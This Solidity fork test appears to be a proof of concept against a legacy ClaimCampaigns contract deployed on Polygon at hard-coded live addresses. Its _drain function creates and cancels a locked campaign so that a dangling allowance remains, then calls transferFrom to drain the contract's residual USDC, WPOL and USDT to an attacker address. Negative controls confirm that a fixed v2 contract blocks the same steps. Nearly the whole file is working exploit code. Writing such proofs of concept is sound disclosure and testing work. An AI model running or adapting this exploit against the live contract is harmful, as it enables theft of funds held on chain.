// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
}
interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
    function transferFrom(address,address,uint256) external returns (bool);
    function allowance(address,address) external view returns (uint256);
}
interface ILegacyCC {
    struct Campaign { address manager; address token; uint256 amount; uint256 end; uint8 tokenLockup; bytes32 root; }
    struct ClaimLockup { address tokenLocker; uint256 start; uint256 cliff; uint256 period; uint256 periods; }
    struct Donation { address tokenLocker; uint256 amount; uint256 rate; uint256 start; uint256 cliff; uint256 period; }
    function createLockedCampaign(bytes16 id, Campaign calldata campaign, ClaimLockup calldata claimLockup, Donation calldata donation) external;
    function cancelCampaign(bytes16 id) external;
    function usedIds(bytes16) external view returns(bool);
}
interface IFixedV2 { function tokenLockers(address) external view returns (bool); }
contract EX80ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LEGACY = 0xBc452fdC8F851d7c5B72e1Fe74DFB63bb793D511;
    address constant FIXEDV2 = 0x8A2725a6f04816A5274dDD9FEaDd3bd0C253C1A6;
    address constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant USDT = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant ATTACKER = address(0xBEEF);
    address constant WHALE = 0xF977814e90dA44bFA03b6295A0616a897441aceC;
    address constant WHALE2 = 0xf89d7b9c864f589bbF53a82105107622B35EaA40;
    event log_named_uint(string key, uint256 val);
    function assertFalse(bool c) internal pure { if(c) revert("assertFalse"); }

    function _drain(address token, bytes16 id, string memory label) internal returns(uint256 residual) {
        residual = IERC20P(token).balanceOf(LEGACY);
        if (residual == 0) return 0;
        uint256 bal0 = IERC20P(token).balanceOf(ATTACKER);
        vm.prank(token == USDT ? WHALE2 : WHALE);
        require(IERC20P(token).transfer(ATTACKER, residual), "fund");
        uint256 g0 = gasleft();
        vm.startPrank(ATTACKER);
        IERC20P(token).approve(LEGACY, residual);
        ILegacyCC.Campaign memory c = ILegacyCC.Campaign(ATTACKER, token, residual, block.timestamp + 1 days, 1, bytes32(0));
        ILegacyCC.ClaimLockup memory cl = ILegacyCC.ClaimLockup(ATTACKER, 0, 0, 1, 1);
        ILegacyCC.Donation memory d = ILegacyCC.Donation(address(0), 0, 0, 0, 0, 0);
        ILegacyCC(LEGACY).createLockedCampaign(id, c, cl, d);
        require(IERC20P(token).allowance(LEGACY, ATTACKER) == residual, "allowance not set");
        ILegacyCC(LEGACY).cancelCampaign(id);
        uint256 afterCancel = IERC20P(token).balanceOf(ATTACKER);
        require(afterCancel == bal0 + residual, "deposit not returned");
        require(IERC20P(token).allowance(LEGACY, ATTACKER) == residual, "allowance not dangling");
        require(IERC20P(token).transferFrom(LEGACY, ATTACKER, residual), "drain failed");
        vm.stopPrank();
        uint256 g1 = gasleft();
        require(IERC20P(token).balanceOf(LEGACY) == 0, "legacy balance not zero");
        emit log_named_uint(string.concat(label, " residual"), residual);
        emit log_named_uint(string.concat(label, " attacker_bal_delta"), IERC20P(token).balanceOf(ATTACKER) - bal0);
        emit log_named_uint(string.concat(label, " exec_gas"), g0 - g1);
    }

    function test_live_polygon_drain_all3() public {
        uint256 u = _drain(USDC, bytes16(uint128(0xEB8001)), "USDC");
        uint256 w = _drain(WPOL, bytes16(uint128(0xEB8002)), "WPOL");
        uint256 t = _drain(USDT, bytes16(uint128(0xEB8003)), "USDT");
        assert(u == 30000);
        assert(w == 100000000000000000);
        assert(t == 20000);
    }

    function test_live_negative_controls() public {
        // 1) no allowance before exploit: direct transferFrom must revert
        vm.prank(ATTACKER);
        (bool ok1,) = USDC.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", LEGACY, ATTACKER, 30000));
        assertFalse(ok1);
        emit log_named_uint("control_direct_transferFrom_without_allowance_ok", ok1 ? 1 : 0);
        // 2) fixed v2 ClaimCampaigns does not allow arbitrary attacker locker
        bool allowed = IFixedV2(FIXEDV2).tokenLockers(ATTACKER);
        assertFalse(allowed);
        emit log_named_uint("control_v2_tokenLockers_attacker", allowed ? 1 : 0);
        // 3) legacy cancel by non-manager reverts after attacker creates
        vm.prank(WHALE);
        require(IERC20P(USDC).transfer(ATTACKER, 30000), "fund");
        vm.startPrank(ATTACKER);
        IERC20P(USDC).approve(LEGACY, 30000);
        ILegacyCC.Campaign memory c = ILegacyCC.Campaign(ATTACKER, USDC, 30000, block.timestamp + 1 days, 1, bytes32(0));
        ILegacyCC.ClaimLockup memory cl = ILegacyCC.ClaimLockup(ATTACKER, 0, 0, 1, 1);
        ILegacyCC.Donation memory d = ILegacyCC.Donation(address(0), 0, 0, 0, 0, 0);
        ILegacyCC(LEGACY).createLockedCampaign(bytes16(uint128(0xEB8F01)), c, cl, d);
        vm.stopPrank();
        vm.prank(address(0xDEAD));
        (bool ok2,) = LEGACY.call(abi.encodeWithSignature("cancelCampaign(bytes16)", bytes16(uint128(0xEB8F01))));
        assertFalse(ok2);
        emit log_named_uint("control_cancel_by_non_manager_ok", ok2 ? 1 : 0);
    }
}
